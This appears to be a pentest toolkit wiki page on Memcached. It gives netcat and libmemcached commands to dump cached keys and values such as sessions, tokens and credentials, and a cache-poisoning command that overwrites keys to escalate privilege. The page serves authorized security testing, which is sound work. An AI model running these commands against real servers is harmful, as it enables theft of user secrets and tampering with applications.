---
service: memcached
title: Memcached
ports: 11211
aliases: memcache
---

# Memcached — quick wins

**When you see it:** 11211/tcp open and `echo "stats" | nc -w1 H 11211` returns `STAT
version ...` with no auth challenge → **stats access is unauthenticated**. That is what
the aranum dispatcher proves; it does not prove you can actually `get` a key's value — ACLs,
hardened builds, and SASL layers can still reject reads even when `stats` answers. Memcached
supports SASL but almost no production deployment enables it, so most "stats" hits do read
through to the cache, just confirm with a bounded `get` before scoping.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target — get
> sign-off before touching cache contents.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-memcached.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-memcached.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `11211`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

`aranumtoolkit/network/dispatchers.json` records no external tool family for this dispatcher — it executes using only stdlib / kernel facilities (raw sockets, `/dev/tcp`, or a shelled builtin) and does not require a third-party binary on the operator's host.

### Phase catalog

- **1 / discovery** — Memcached reachability
- **2 / enumeration** — Text dump + stats check

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v17 real-daemon sweep (v0.36.17): confirmed LIVE-REAL-FINDING.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
echo "stats"         | nc -w1 H 11211   # STAT version X.Y.Z + uptime/connections/bytes (this is what the dispatcher gates on)
echo "stats slabs"   | nc -w1 H 11211   # slab classes with active items
echo "stats items"   | nc -w1 H 11211   # item counts per slab class (look for non-zero)
echo "stats sizes"   | nc -w1 H 11211   # histogram of value sizes — hints at what's cached
echo "stats settings"| nc -w1 H 11211   # runtime config: UDP enabled?, max item size, SASL on?
```

## Quick wins

### Dump all keys and values
```sh
# 1. Find active slab IDs from "stats items" — note each <slab_id>
echo "stats cachedump <slab_id> 0" | nc -w1 H 11211   # 0 = unlimited keys
# 2. Retrieve a key
echo "get <KEY>" | nc -w1 H 11211
```
*Why:* `cachedump` lists every key in a slab class; `get` retrieves the raw value. Sessions,
tokens, serialised objects, and plaintext credentials often live here.

### Bulk dump with libmemcached
```sh
# install: apt install libmemcached-tools
memcstat  --servers=H            # server stats
memcdump  --servers=H            # all key names
memccat   --servers=H <KEY>      # value for a specific key
```
*Why:* faster than manual netcat loops; `memcdump` handles multi-slab iteration
automatically.

### nmap enumeration
```sh
nmap -n -sV --script memcached-info -p 11211 H
```
*Why:* version, platform, and stats in one pass without netcat.

### Cache poisoning ✏️
```sh
# Replace an existing key's value (TTL in seconds; 0 = no expiry)
printf "set <KEY> 0 0 <len>\r\n<NEW_VALUE>\r\n" | nc -w1 H 11211
```
*Why:* if the application trusts cached values for auth decisions (e.g. `is_admin`, session
roles), overwriting the key can escalate privilege without touching the database. Requires
knowing the key name from the dump step above.

## aranum helpers
- `enum-memcached.sh` — dispatcher. Sends four `stats` variants (`stats`, `stats slabs`,
  `stats items`, `stats sizes`, `stats settings`) over TCP via `nc`, then **samples up to 50
  key names from each of the first five slab IDs** using `stats cachedump`. **No key values
  are retrieved** — the helper only captures names into `keys_slab<id>_<port>.txt`. If "Dump
  all keys and values" below sounds like work the helper already did, it did not: the list is
  your starting point for the follow-up `get <KEY>` commands.
- After an aranum run, decide next from `keys_slab<N>_<port>.txt`: prioritise key names
  containing `session`, `token`, `auth`, `user`, `cookie`, `csrf`, or app-specific prefixes;
  issue a bounded `get` on one or two of them; then enumerate the *remaining* slabs (6+) by
  hand if the top-five sample was inconclusive.

## Gotchas
- Data is volatile — keys appear and disappear between requests; run dumps quickly after
  confirming activity in `stats items`.
- The dispatcher probes **TCP only**. UDP 11211 is a separate attack surface (Memcrashed /
  **CVE-2018-1000115** amplification) that requires its own authorized check — `nc -u` works
  for stats but is unreliable for multi-packet responses. UDP was enabled by default up through
  Memcached 1.5.5 and **disabled by default from 1.5.6 onward**, so the version string in
  `stats_<port>.txt` tells you whether UDP exposure is a plausible default or a config choice.
- `stats cachedump` is disabled on some hardened builds (returns `CLIENT_ERROR`); the
  dispatcher's `keys_slab*.txt` files will contain the error text — use `memcdump` from
  `libmemcached-tools` as a fallback and check `stats settings` for `maxconns_fast`,
  `disable_cas`, or policy-related keys that explain the refusal.
- SASL auth (rare, 1.5.6+) shows up as `ERROR` on raw commands. If `stats settings` reports
  `auth_enabled_sasl: yes`, raw-command silence is intended and stats-only hits are legitimate.
- The dispatcher hard-codes `timeout 5` on the outer command and `nc -w 3` on the inner read —
  the parsed `--timeout` flag is accepted but not actually passed down.
- Default max item size is 1 MB; values silently truncate if the stored object is larger.

## Sources
- HackTricks `11211-memcache` (ivanversluis/pentest-hacktricks mirror); libmemcached-tools
  man pages; Shodan dork `port:11211 "STAT pid"`.

<!-- rev10:capabilities:start -->
<!-- synced from enum-memcached.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`

### External tools used

`nc`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-memcached.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `memcached:alpine`

**Wire-protocol surface:** memcached:alpine serves the memcached text protocol on 11211/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.09s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

